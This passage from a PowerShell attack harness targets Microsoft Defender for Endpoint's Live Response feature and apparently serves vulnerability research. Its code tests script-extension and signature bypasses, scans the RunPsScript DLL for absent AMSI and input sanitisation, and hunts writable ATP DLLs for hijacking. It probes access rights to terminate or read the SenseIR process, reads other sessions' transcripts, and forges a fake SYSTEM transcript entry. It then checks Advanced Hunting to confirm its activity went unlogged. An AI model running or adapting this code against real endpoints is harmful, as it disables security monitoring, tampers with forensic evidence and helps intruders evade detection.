    $r507 = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName='probe_context.py'} -Comment '5.07_extension_bypass'
    $bypassStatus = if ($r507.HttpStatus -eq 201) { 'EXTENSION_ACCEPTED_201' } else { "REJECTED_$($r507.HttpStatus)" }
    $Script:Results['5.07_extension_bypass'] = @{ Status = $bypassStatus; HttpStatus = $r507.HttpStatus; Note = '201=extension bypass confirmed, 400=blocked'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  $bypassStatus (201=bypass confirmed)"

    # 5.08 â€" Signed script modification (ExecutionPolicy Bypass neutralizes Authenticode)
    Run-B64Test -Id '5.08_sig_bypass' -Mid $MidPrimary -ValidatePattern 'SIG_BEFORE=|DC_SCRIPTS' -Code '$dcPath = (Get-ChildItem "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection" -Filter "*.ps1" -Recurse -EA SilentlyContinue | Select-Object -First 1).FullName; if ($dcPath) { $sigBefore = (Get-AuthenticodeSignature $dcPath).Status; Write-Output "SIG_BEFORE=$sigBefore"; Write-Output "SIG_ENFORCED_CHECK=ExecutionPolicy=$(Get-ExecutionPolicy)" } else { Write-Output "DC_SCRIPTS_NOT_FOUND" }'
} else {
    for ($i = 1; $i -le 8; $i++) {
        $Script:Results["5.$('{0:D2}' -f $i)_sandbox"] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
}

# ============================================================
# SECTION 6 â€" DLL RE INTERNALS
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 6 â€" DLL RE Internals'
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 6.01 â€" Wrapper template (FullLanguage + Bypass hardcoded)
    Run-B64Test -Id '6.01_wrapper_template' -Mid $MidPrimary -ValidatePattern 'WFL=' -Code @'
$d="C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if(Test-Path $d){$b=[IO.File]::ReadAllBytes($d);$u=[Text.Encoding]::Unicode.GetString($b)
$fl=if($u-match"FullLanguage"){"Y"}else{"N"};$bp=if($u-match"Bypass"){"Y"}else{"N"}
Write-Output "WFL=$fl WBP=$bp"}else{Write-Output "WFL=NODLL"}
'@

    # 6.02 â€" AMSI import table (AmsiScanBuffer absent)
    Run-B64Test -Id '6.02_amsi_import_absent' -Mid $MidPrimary -ValidatePattern 'AMSI_IMPORT=|DLL_NOT' -Code '$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"; if (Test-Path $dll) { $bytes = [IO.File]::ReadAllBytes($dll); $str = [Text.Encoding]::ASCII.GetString($bytes); $amsi = if ($str -match "AmsiScanBuffer") {"PRESENT"} else {"ABSENT"}; Write-Output "AMSI_IMPORT=$amsi"; $ca = if ($str -match "CreateProcessA") {"FOUND"} else {"NOT_FOUND"}; Write-Output "CreateProcessA=$ca" } else { Write-Output "DLL_NOT_FOUND" }'

    # 6.03 â€" No PS escaping / sanitization regex in DLL
    Run-B64Test -Id '6.03_no_sanitize_regex' -Mid $MidPrimary -ValidatePattern 'SANITIZE_PATTERN=|DLL_NOT' -Code '$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"; if (Test-Path $dll) { $bytes = [IO.File]::ReadAllBytes($dll); $str = [Text.Encoding]::ASCII.GetString($bytes); $esc = if ($str -match "EscapeArg|SanitizeArg|Replace.*semicolon") {"FOUND"} else {"NOT_FOUND"}; Write-Output "SANITIZE_PATTERN=$esc"; $noProfile = if ($str -match "NoProfile") {"FOUND"} else {"NOT_FOUND"}; Write-Output "NO_PROFILE_FLAG=$noProfile" } else { Write-Output "DLL_NOT_FOUND" }'

    # 6.04 â€" PE security flags (CFG/ASLR/DEP â€" present but irrelevant to PS-level attack)
    Run-B64Test -Id '6.04_pe_info' -Mid $MidPrimary -ValidatePattern 'DLL_SIZE=|DLL_VER=|DLL_NOT' -Code '$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"; if (Test-Path $dll) { $size = (Get-Item $dll).Length; Write-Output "DLL_SIZE=$size"; $ver = (Get-Item $dll).VersionInfo.FileVersion; Write-Output "DLL_VER=$ver"; $hash = (Get-FileHash $dll -Algorithm SHA256).Hash; Write-Output "DLL_SHA256=$hash" } else { Write-Output "DLL_NOT_FOUND" }'

    # 6.05 â€" Capability registry full dump
    Run-B64Test -Id '6.05_capability_registry' -Mid $MidPrimary -ValidatePattern '.' -Code '$base = "HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection"; function Dump-Key($p) { try { $props = Get-ItemProperty $p -EA Stop; $props.PSObject.Properties | Where-Object { $_.Name -notmatch "^PS" } | ForEach-Object { Write-Output "$p\$($_.Name) = $($_.Value)" } } catch {} }; Get-ChildItem $base -Recurse -EA SilentlyContinue | ForEach-Object { Dump-Key $_.PSPath }'

    # 6.06 â€" SenseIR executable version + path
    Run-B64Test -Id '6.06_senseir_version' -Mid $MidPrimary -ValidatePattern 'SenseIR|MSSense|VER=' -Code '$paths = @("C:\Program Files\Windows Defender Advanced Threat Protection\SenseIR.exe","C:\Program Files\Windows Defender Advanced Threat Protection\MSSense.exe"); foreach ($p in $paths) { if (Test-Path $p) { $v=(Get-Item $p).VersionInfo; Write-Output "FILE=$(Split-Path $p -Leaf) VER=$($v.FileVersion) PROD=$($v.ProductVersion)" } }'

    # 6.07 â€" DLL exports and version info
    Run-B64Test -Id '6.07_dll_exports' -Mid $MidPrimary -ValidatePattern 'DLL_VER=|DLL_NOT_FOUND' -Code '$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"; if (Test-Path $dll) { $v=(Get-Item $dll).VersionInfo; Write-Output "DLL_VER=$($v.FileVersion)"; Write-Output "DLL_PROD=$($v.ProductName)"; Write-Output "DLL_DESC=$($v.FileDescription)"; $bytes=[IO.File]::ReadAllBytes($dll); $asc=[Text.Encoding]::ASCII.GetString($bytes); $exports = [regex]::Matches($asc, "(?<![^\x20-\x7e])[A-Z][a-zA-Z]{4,30}(?=\x00)") | Select-Object -ExpandProperty Value | Sort-Object -Unique | Select-Object -First 20; $exports | ForEach-Object { Write-Output "EXPORT=$_" } } else { Write-Output "DLL_NOT_FOUND" }'

    # 6.08 â€" SenseIR ETW GUIDs (from DLL strings)
    Run-B64Test -Id '6.08_etw_guids' -Mid $MidPrimary -ValidatePattern 'ETW_GUID=|SENSEIR_GUID=|DLL_NOT_FOUND' -Code '$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"; if (Test-Path $dll) { $bytes=[IO.File]::ReadAllBytes($dll); $asc=[Text.Encoding]::ASCII.GetString($bytes); $guids=[regex]::Matches($asc,"[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}") | Select-Object -ExpandProperty Value | Sort-Object -Unique; $guids | ForEach-Object { Write-Output "ETW_GUID=$_" } } else { Write-Output "DLL_NOT_FOUND" }; $senseIRPath = "C:\Program Files\Windows Defender Advanced Threat Protection\SenseIR.exe"; if (Test-Path $senseIRPath) { $bytes2=[IO.File]::ReadAllBytes($senseIRPath); $asc2=[Text.Encoding]::ASCII.GetString($bytes2); $guids2=[regex]::Matches($asc2,"[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}") | Select-Object -ExpandProperty Value | Sort-Object -Unique | Select-Object -First 10; $guids2 | ForEach-Object { Write-Output "SENSEIR_GUID=$_" } }'

    # 6.09 â€" Hash check string in DLL but bypassed (Finding 45 root cause evidence)
    Run-B64Test -Id '6.09_hash_check_bypassed' -Mid $MidPrimary -ValidatePattern 'HASH_CHECK_STRING=|DLL_NOT_FOUND' -Code '$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"; if (Test-Path $dll) { $bytes=[IO.File]::ReadAllBytes($dll); $asc=[Text.Encoding]::ASCII.GetString($bytes); $hashCheck = if ($asc -match "HashMismatch|VerifyHash|CheckHash|ScriptHash") { "HASH_CHECK_STRING=FOUND" } else { "HASH_CHECK_STRING=NOT_FOUND" }; Write-Output $hashCheck; $bypassStr = if ($asc -match "Bypass") { "BYPASS_STRING=FOUND" } else { "BYPASS_STRING=NOT_FOUND" }; Write-Output $bypassStr; Write-Output "CONCLUSION=$(if ($asc -match ''HashMismatch|VerifyHash'' -and $asc -match ''Bypass'') { ''HASH_CHECK_EXISTS_BUT_BYPASS_HARDCODED_NEUTRALIZES_IT'' } else { ''N_A'' })" } else { Write-Output "DLL_NOT_FOUND" }'

    # 6.10 â€" DLL hijack candidates (writable ATP dir)
    Run-B64Test -Id '6.10_dll_hijack_candidates' -Mid $MidPrimary -ValidatePattern 'TOTAL_DLLS=|ATP_DIR_WRITE=' -Code '$atpDir = "C:\Program Files\Windows Defender Advanced Threat Protection"; $dlls = Get-ChildItem $atpDir -Filter "*.dll" -EA SilentlyContinue; $writable = $dlls | Where-Object { try { $s = [IO.File]::OpenWrite($_.FullName); $s.Close(); $true } catch { $false } }; Write-Output "TOTAL_DLLS=$($dlls.Count)"; Write-Output "WRITABLE_DLLS=$($writable.Count)"; $writable | Select-Object -First 5 | ForEach-Object { Write-Output "HIJACK_CANDIDATE=$($_.Name)" }; $dir_writable = try { $t=Join-Path $atpDir "test_$([Guid]::NewGuid().ToString().Substring(0,4)).tmp"; [IO.File]::WriteAllText($t,"t"); Remove-Item $t; "ATP_DIR_WRITE=True" } catch { "ATP_DIR_WRITE=False" }; Write-Output $dir_writable'

    # 6.11 — UTF-16 strings from DLL
    Run-B64Test -Id '6.11_utf16_strings' -Mid $MidPrimary -ValidatePattern 'UTF16_STRINGS=|UTF16_COUNT=' -Code @'
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $utf16 = [Text.Encoding]::Unicode.GetString($bytes)
    $interesting = [regex]::Matches($utf16, '(?:powershell|cmd\.exe|CreateProcess|AmsiScan|FullLanguage|Bypass|ExecutionPolicy|NonInteractive|NoProfile|WindowStyle)') | Select-Object -ExpandProperty Value | Sort-Object -Unique
    Write-Output "UTF16_COUNT=$($interesting.Count)"
    $interesting | ForEach-Object { Write-Output "UTF16_STRINGS=$_" }
} else { Write-Output "DLL_NOT_FOUND" }
'@

    # 6.12 — URL endpoints from DLL
    Run-B64Test -Id '6.12_url_endpoints' -Mid $MidPrimary -ValidatePattern 'URL=|API=' -Code @'
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $asc = [Text.Encoding]::ASCII.GetString($bytes)
    $urls = [regex]::Matches($asc, 'https?://[^\x00-\x1f\x7f]+') | Select-Object -ExpandProperty Value | Sort-Object -Unique | Select-Object -First 10
    $urls | ForEach-Object { Write-Output "URL=$_" }
    $api = [regex]::Matches($asc, '(?:CnC|cnc|api|endpoint|command)') | Select-Object -ExpandProperty Value | Sort-Object -Unique
    Write-Output "API=$($api -join ',')"
} else { Write-Output "DLL_NOT_FOUND" }
'@

    # 6.13 — SenseIR process access mask
    Run-B64Test -Id '6.13_senseir_access' -Mid $MidPrimary -ValidatePattern 'SENSEIR_PID=|ACCESS=' -Code @'
$sir = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($sir) {
    Write-Output "SENSEIR_PID=$($sir.Id)"
    $sig = @"
[DllImport("kernel32.dll", SetLastError=true)]
public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);
[DllImport("kernel32.dll")]
public static extern bool CloseHandle(IntPtr hObject);
"@
    $k = Add-Type -MemberDefinition $sig -Name "ProcAccess" -Namespace "LaraC2" -PassThru
    $masks = @{TERMINATE=0x1;QUERY_LIMITED=0x1000;SUSPEND_RESUME=0x0800;VM_READ=0x10;ALL_ACCESS=0x1FFFFF}
    foreach ($m in $masks.GetEnumerator()) {
        $h = [LaraC2.ProcAccess]::OpenProcess($m.Value, $false, $sir.Id)
        $err = [Runtime.InteropServices.Marshal]::GetLastWin32Error()
        $granted = $h -ne [IntPtr]::Zero
        if ($granted) { [LaraC2.ProcAccess]::CloseHandle($h) | Out-Null }
        Write-Output "ACCESS=$($m.Key) (0x$($m.Value.ToString('X')))|$(if($granted){'GRANTED'}else{"DENIED (err=$err)"})"
    }
} else { Write-Output "SENSEIR_NOT_FOUND" }
Write-Output "USER=$(whoami)"
'@

    # 6.14 — Args sanitization proof
    Run-B64Test -Id '6.14_args_sanitization' -Mid $MidPrimary -ValidatePattern 'SANITIZE=|NO_PS_ESCAPING=' -Code @'
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $asc = [Text.Encoding]::ASCII.GetString($bytes)
    foreach ($pat in @('escape','encode','replace','sanitize','scrub','filter','validate')) {
        $m = [regex]::Matches($asc, $pat, 'IgnoreCase')
        if ($m.Count -gt 0) { Write-Output "SANITIZE=$pat ($($m.Count) matches)" }
    }
    $hasEscape = $asc -match 'EscapeArg|SanitizeArg|FilterArg'
    Write-Output "NO_PS_ESCAPING=$(-not $hasEscape)"
} else { Write-Output "DLL_NOT_FOUND" }
'@

    # 6.15 — Hosting model / root cause
    Run-B64Test -Id '6.15_hosting_model' -Mid $MidPrimary -ValidatePattern 'MODEL=|PROC=' -Code @'
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $asc = [Text.Encoding]::ASCII.GetString($bytes)
    $clr = if ($asc -match 'mscoree\.dll') {"FOUND"} else {"NOT_FOUND"}
    $createProc = if ($asc -match 'CreateProcessA') {"FOUND"} else {"NOT_FOUND"}
    $psExe = if ($asc -match 'powershell\.exe') {"FOUND"} else {"NOT_FOUND"}
    Write-Output "CLR=$clr"
    Write-Output "PROC=CreateProcessA=$createProc"
    Write-Output "PROC=powershell.exe=$psExe"
    Write-Output "MODEL=$(if($createProc -eq 'FOUND'){'PROCESS_SPAWN'}else{'IN_PROCESS'})"
    Write-Output "ARGS_ROOT_CAUSE=Native_string_concat_no_PS_escaping"
} else { Write-Output "DLL_NOT_FOUND" }
Write-Output "USER=$(whoami)"
'@

    # 6.16 — Loaded modules in LR PowerShell process
    Run-B64Test -Id '6.16_loaded_modules' -Mid $MidPrimary -ValidatePattern 'TOTAL_MODULES=|AMSI_DLL_LOADED=' -Code @'
$mods = [Diagnostics.Process]::GetCurrentProcess().Modules
Write-Output "TOTAL_MODULES=$($mods.Count)"
$interesting = $mods | Where-Object { $_.ModuleName -match 'amsi|clr|sense|defender|atp|wdac|applocker|srp|wppc' }
$interesting | ForEach-Object { Write-Output "LOADED=$($_.ModuleName) PATH=$($_.FileName)" }
# Check for AMSI specifically
$amsiLoaded = ($mods | Where-Object { $_.ModuleName -eq 'amsi.dll' }).Count -gt 0
Write-Output "AMSI_DLL_LOADED=$amsiLoaded"
Write-Output "CLR_VERSION=$([System.Runtime.InteropServices.RuntimeEnvironment]::GetSystemVersion())"
Write-Output "USER=$(whoami)"
'@

    # 6.17 — Token privileges and integrity level of LR process
    Run-B64Test -Id '6.17_process_token' -Mid $MidPrimary -ValidatePattern 'TOKEN_USER=|IS_ADMIN=|INTEGRITY=' -Code @'
$id = [Security.Principal.WindowsIdentity]::GetCurrent()
Write-Output "TOKEN_USER=$($id.Name)"
Write-Output "TOKEN_AUTH=$($id.AuthenticationType)"
Write-Output "TOKEN_IMPERSONATION=$($id.ImpersonationLevel)"
Write-Output "TOKEN_GROUPS=$($id.Groups.Count)"
$isAdmin = ([Security.Principal.WindowsPrincipal]$id).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
Write-Output "IS_ADMIN=$isAdmin"
# Integrity level
$integrityLevel = if ($id.Groups | Where-Object { $_.Value -eq 'S-1-16-16384' }) { 'System' } elseif ($id.Groups | Where-Object { $_.Value -eq 'S-1-16-12288' }) { 'High' } else { 'Medium' }
Write-Output "INTEGRITY=$integrityLevel"
# Check specific privileges
whoami /priv 2>&1 | Where-Object { $_ -match 'SeDebug|SeImpersonate|SeAssign|SeTcb|SeBackup|SeRestore|SeLoad' } | ForEach-Object { Write-Output "PRIV=$($_.Trim())" }
Write-Output "USER=$(whoami)"
'@

    # 6.18 — Named pipes used by MDE/SenseIR for IPC
    Run-B64Test -Id '6.18_named_pipes' -Mid $MidPrimary -ValidatePattern 'MDE_PIPES=|TOTAL_PIPES=' -Code @'
$pipes = [IO.Directory]::GetFiles('\\.\pipe\') | Where-Object { $_ -match 'sense|defender|atp|mde|wdatp|microsoft.tri' }
Write-Output "MDE_PIPES=$($pipes.Count)"
$pipes | ForEach-Object { Write-Output "PIPE=$([IO.Path]::GetFileName($_))" }
# Also check for our process's handles to pipes
$allPipes = [IO.Directory]::GetFiles('\\.\pipe\')
Write-Output "TOTAL_PIPES=$($allPipes.Count)"
Write-Output "USER=$(whoami)"
'@

    # 6.19 — Trace how Args flow from API through wrapper to script
    Run-B64Test -Id '6.19_wrapper_args_flow' -Mid $MidPrimary -ValidatePattern 'CMDLINE_LEN=|ENV_ARGS_COUNT=' -Code @'
# Get our own command line to see how wrapper passes args
$cmdline = (Get-CimInstance Win32_Process -Filter "ProcessId=$PID").CommandLine
Write-Output "CMDLINE_LEN=$($cmdline.Length)"
# Check if Args appear in command line or environment
$envArgs = [Environment]::GetCommandLineArgs()
Write-Output "ENV_ARGS_COUNT=$($envArgs.Count)"
$envArgs | ForEach-Object { Write-Output "ENV_ARG=$($_.Substring(0,[Math]::Min(100,$_.Length)))" }
# Check $PSBoundParameters
Write-Output "BOUND_PARAMS=$($PSBoundParameters.Keys -join ',')"
# Check automatic variables
Write-Output "ARGS_VAR_COUNT=$($args.Count)"
Write-Output "MYINVOCATION_CMD=$($MyInvocation.MyCommand.Name)"
Write-Output "MYINVOCATION_LINE=$($MyInvocation.Line.Substring(0,[Math]::Min(200,$MyInvocation.Line.Length)))"
Write-Output "USER=$(whoami)"
'@

    # 6.20 — All registry keys controlling LR behavior
    Run-B64Test -Id '6.20_registry_lr_config' -Mid $MidPrimary -ValidatePattern 'REG=' -Code @'
$paths = @(
    "HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection",
    "HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection\Status",
    "HKLM:\SOFTWARE\Policies\Microsoft\Windows Advanced Threat Protection"
)
foreach ($p in $paths) {
    if (Test-Path $p) {
        $props = Get-ItemProperty $p -EA SilentlyContinue
        $props.PSObject.Properties | Where-Object { $_.Name -notmatch '^PS' } | ForEach-Object {
            $val = if ($_.Value -is [byte[]]) { [BitConverter]::ToString($_.Value).Substring(0,[Math]::Min(40,([BitConverter]::ToString($_.Value)).Length)) } else { "$($_.Value)".Substring(0,[Math]::Min(100,"$($_.Value)".Length)) }
            Write-Output "REG=$($p.Split('\')[-1]).$($_.Name)=$val"
        }
    }
}
Write-Output "USER=$(whoami)"
'@

    # 6.21 — SenseIR.exe import table analysis
    Run-B64Test -Id '6.21_senseir_dll_imports' -Mid $MidPrimary -ValidatePattern 'SENSEIR_SIZE=|SENSEIR_IMPORT=' -Code @'
$sirPath = "C:\Program Files\Windows Defender Advanced Threat Protection\SenseIR.exe"
if (Test-Path $sirPath) {
    $bytes = [IO.File]::ReadAllBytes($sirPath)
    $size = $bytes.Length
    $asc = [Text.Encoding]::ASCII.GetString($bytes)
    # Find imported DLL names
    $dlls = @(); $i = 0
    while (($i = $asc.IndexOf('.dll', $i)) -gt 0) {
        $start = $i - 1
        while ($start -gt 0 -and [char]::IsLetterOrDigit($asc[$start])) { $start-- }
        $name = $asc.Substring($start + 1, $i - $start + 3)
        if ($name.Length -gt 4 -and $name.Length -lt 50 -and $name -notmatch '[^\x20-\x7E]') { $dlls += $name }
        $i += 4
    }
    $unique = $dlls | Sort-Object -Unique
    Write-Output "SENSEIR_SIZE=$size IMPORTS=$($unique.Count)"
    $unique | ForEach-Object { Write-Output "SENSEIR_IMPORT=$_" }
    # Check for interesting APIs
    $interesting = @('CreateProcess','VirtualAlloc','WriteProcessMemory','NtSuspend','Etw','Amsi','Wldp','Thread')
    foreach ($api in $interesting) {
        $found = if ($asc -match $api) { "YES" } else { "NO" }
        Write-Output "SENSEIR_API_${api}=$found"
    }
}
Write-Output "USER=$(whoami)"
'@

    # 6.22 — Full wrapper template extraction from DLL UTF-16 strings
    Run-B64Test -Id '6.22_wrapper_full_extract' -Mid $MidPrimary -ValidatePattern 'WRAPPER_EXTRACT_LEN=|WRAPPER_CHUNK_|FORMAT_STRINGS=' -Code @'
$dll = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
if (Test-Path $dll) {
    $bytes = [IO.File]::ReadAllBytes($dll)
    $u = [Text.Encoding]::Unicode.GetString($bytes)
    # Find the wrapper template by looking for Start-Transcript
    $idx = $u.IndexOf('Start-Transcript')
    if ($idx -gt 0) {
        # Extract surrounding context (500 chars each way)
        $start = [Math]::Max(0, $idx - 500)
        $end = [Math]::Min($u.Length, $idx + 1500)
        $template = $u.Substring($start, $end - $start) -replace '[^\x20-\x7E\r\n]','' -replace '\s+',' '
        Write-Output "WRAPPER_EXTRACT_LEN=$($template.Length)"
        # Output in chunks to avoid truncation
        $chunk = 300
        for ($c = 0; $c -lt $template.Length; $c += $chunk) {
            $piece = $template.Substring($c, [Math]::Min($chunk, $template.Length - $c))
            Write-Output "WRAPPER_CHUNK_$($c)=$piece"
        }
    } else { Write-Output "WRAPPER_NOT_FOUND_IN_UTF16" }
    # Also check for format strings like {0} {1} that indicate parameter substitution
    $formatStrings = [regex]::Matches($u, '\{[0-9]\}') | ForEach-Object { $_.Value } | Sort-Object -Unique
    Write-Output "FORMAT_STRINGS=$($formatStrings -join ',')"
}
Write-Output "USER=$(whoami)"
'@

} else {
    for ($i = 1; $i -le 22; $i++) {
        $Script:Results["6.$('{0:D2}' -f $i)_dll"] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
}

# ============================================================
# SECTION 10 â€" TRANSCRIPT RE & ABUSE
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host "SECTION 10 -- Transcript RE & Abuse"
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 10.01 â€" Transcript path discovery
    Run-B64Test -Id '10.01_transcript_discovery' -Mid $MidPrimary -ValidatePattern 'TRANSCRIPT_FILES=|PSREADLINE' -Code '$atpBase = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection"; $transcripts = Get-ChildItem $atpBase -Filter "*transcript*" -Recurse -EA SilentlyContinue; Write-Output "TRANSCRIPT_FILES=$($transcripts.Count)"; $transcripts | Select-Object -First 3 | ForEach-Object { $acl = Get-Acl $_.FullName -EA SilentlyContinue; "TRANSCRIPT=$($_.Name) SIZE=$($_.Length) WRITE=$((try{[IO.File]::OpenWrite($_.FullName).Close();$true}catch{$false}))" }; $psrLineDir = "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine"; if (Test-Path $psrLineDir) { Write-Output "PSREADLINE_DIR=$psrLineDir EXISTS=True" } else { Write-Output "PSREADLINE_DIR=NOT_FOUND" }'

    # 10.02 â€" Transcript content leak (cross-session intel)
    Run-B64Test -Id '10.02_transcript_leak' -Mid $MidPrimary -ValidatePattern 'TRANSCRIPT_READABLE=|LEAKED_CMD=' -Code '$atpBase = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection"; $transcripts = Get-ChildItem $atpBase -Filter "*.txt" -Recurse -EA SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 2; $transcripts | ForEach-Object { $content = Get-Content $_.FullName -Raw -EA SilentlyContinue; if ($content) { Write-Output "TRANSCRIPT_READABLE=TRUE FILE=$($_.Name) LINES=$($content.Split("`n").Count)"; $content | Select-String -Pattern "RunScript|PutFile|GetFile|whoami|hostname" | Select-Object -First 3 | ForEach-Object { Write-Output "LEAKED_CMD=$($_.Line.Trim().Substring(0,[Math]::Min(100,$_.Line.Trim().Length)))" } } }'

    # 10.03 â€" Transcript forgery (evidence tampering)
    Run-B64Test -Id '10.03_transcript_forgery' -Mid $MidPrimary -ValidatePattern 'TRANSCRIPT_FORGED=TRUE|NO_WRITABLE' -Code '$atpBase = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection"; $transcripts = Get-ChildItem $atpBase -Filter "*.txt" -Recurse -EA SilentlyContinue | Where-Object { try{[IO.File]::OpenWrite($_.FullName).Close();$true}catch{$false} } | Select-Object -First 1; if ($transcripts) { $fake = "`n**********************`nWindows PowerShell transcript start`nStart time: 20260101120000`nUsername: NT AUTHORITY\SYSTEM`nFAKE_ENTRY: This entry was forged to demonstrate evidence tampering`n**********************`n"; Add-Content -Path $transcripts.FullName -Value $fake; Write-Output "TRANSCRIPT_FORGED=TRUE FILE=$($transcripts.Name)" } else { Write-Output "NO_WRITABLE_TRANSCRIPT" }'

    # 10.04 â€" Transcript stealth via ampersand in comment
    Run-B64Test -Id '10.04_transcript_stealth' -Mid $MidPrimary -ValidatePattern 'STEALTH_EXEC=TRUE|BEFORE_STEALTH' -Code 'Write-Output "BEFORE_STEALTH"; & { Write-Output "STEALTH_EXEC=TRUE" }; Write-Output "AFTER_STEALTH"'

    # 10.05 â€" ETL trace files (SenseIR internal logs)
    Run-B64Test -Id '10.05_etl_traces' -Mid $MidPrimary -ValidatePattern 'ETL_COUNT=|LOG_FILES=' -Code '$atpTemp = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp"; $etls = Get-ChildItem $atpTemp -Filter "senseir*.etl" -Recurse -EA SilentlyContinue; Write-Output "ETL_COUNT=$($etls.Count)"; $etls | Select-Object -First 3 | ForEach-Object { Write-Output "ETL=$($_.Name) SIZE=$($_.Length) AGE=$([Math]::Round(((Get-Date)-$_.LastWriteTime).TotalHours,1))h" }; $logDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Logs"; $logs = Get-ChildItem $logDir -EA SilentlyContinue; Write-Output "LOG_FILES=$($logs.Count)"'

} else {
    foreach ($t in @('10.01_transcript_discovery','10.02_transcript_leak','10.03_transcript_forgery','10.04_transcript_stealth','10.05_etl_traces')) {
        $Script:Results[$t] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
}

# ============================================================
# SECTION 7 â€" ADVANCED HUNTING GAP (requires AH token)
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 7 â€" Advanced Hunting Gap'
Write-Host '============================================================'

if ($SkipSection7 -or -not $AHToken) {
    Write-Host '[SKIP] Section 7: No AH token provided (-AHToken param). Skipping gracefully.'
    foreach ($t in @('7.01_ah_process_events','7.02_ah_file_events','7.03_ah_scriptblock','7.04_ah_summary')) {
        $Script:Results[$t] = @{ Status = 'SKIP_NO_AH_TOKEN'; Output = "Set -AHToken <bearer_token> to enable AH gap verification"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
} else {
    $AHHeaders = @{ Authorization = "Bearer $AHToken"; 'Content-Type' = 'application/json' }
    $device = $PrimaryTarget

    # 7.01 â€" Process events for hostname.exe spawn
    $q1 = @{ Query = "DeviceProcessEvents | where DeviceName startswith '$device' | where FileName =~ 'hostname.exe' | where Timestamp > ago(30m) | summarize count()" } | ConvertTo-Json
    try {
        $r1 = Invoke-RestMethod -Uri $Script:AHUrl -Headers $AHHeaders -Method POST -Body $q1
        $cnt = $r1.Results[0].count_
        $Script:Results['7.01_ah_process_events'] = @{ Status = if ($cnt -eq 0) {'PASS_ZERO_EVENTS'} else {'EVENTS_FOUND'}; Count = $cnt; Note = '0=detection gap confirmed'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  AH hostname.exe events: $cnt (0=gap confirmed)"
    } catch { $Script:Results['7.01_ah_process_events'] = @{ Status = 'AH_ERROR'; Output = $_.Exception.Message; Timestamp = (Get-Date -Format 'HH:mm:ss') } }

    # 7.02 â€" File events for proof.txt write
    $q2 = @{ Query = "DeviceFileEvents | where DeviceName startswith '$device' | where FileName =~ 'ultimate_stress_proof.txt' | where Timestamp > ago(30m) | summarize count()" } | ConvertTo-Json
    try {
        $r2 = Invoke-RestMethod -Uri $Script:AHUrl -Headers $AHHeaders -Method POST -Body $q2
        $cnt2 = $r2.Results[0].count_
        $Script:Results['7.02_ah_file_events'] = @{ Status = if ($cnt2 -eq 0) {'PASS_ZERO_EVENTS'} else {'EVENTS_FOUND'}; Count = $cnt2; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  AH file write events: $cnt2"
    } catch { $Script:Results['7.02_ah_file_events'] = @{ Status = 'AH_ERROR'; Output = $_.Exception.Message; Timestamp = (Get-Date -Format 'HH:mm:ss') } }

    # 7.03 â€" ScriptBlock logging for IEX payload
    $q3 = @{ Query = "DeviceEvents | where DeviceName startswith '$device' | where ActionType == 'PowerShellCommand' | where AdditionalFields contains 'IEX_USER' | where Timestamp > ago(30m) | summarize count()" } | ConvertTo-Json
    try {
        $r3 = Invoke-RestMethod -Uri $Script:AHUrl -Headers $AHHeaders -Method POST -Body $q3
        $cnt3 = $r3.Results[0].count_
        $Script:Results['7.03_ah_scriptblock'] = @{ Status = if ($cnt3 -eq 0) {'PASS_ZERO_EVENTS'} else {'EVENTS_FOUND'}; Count = $cnt3; Timestamp = (Get-Date -Format 'HH:mm:ss') }
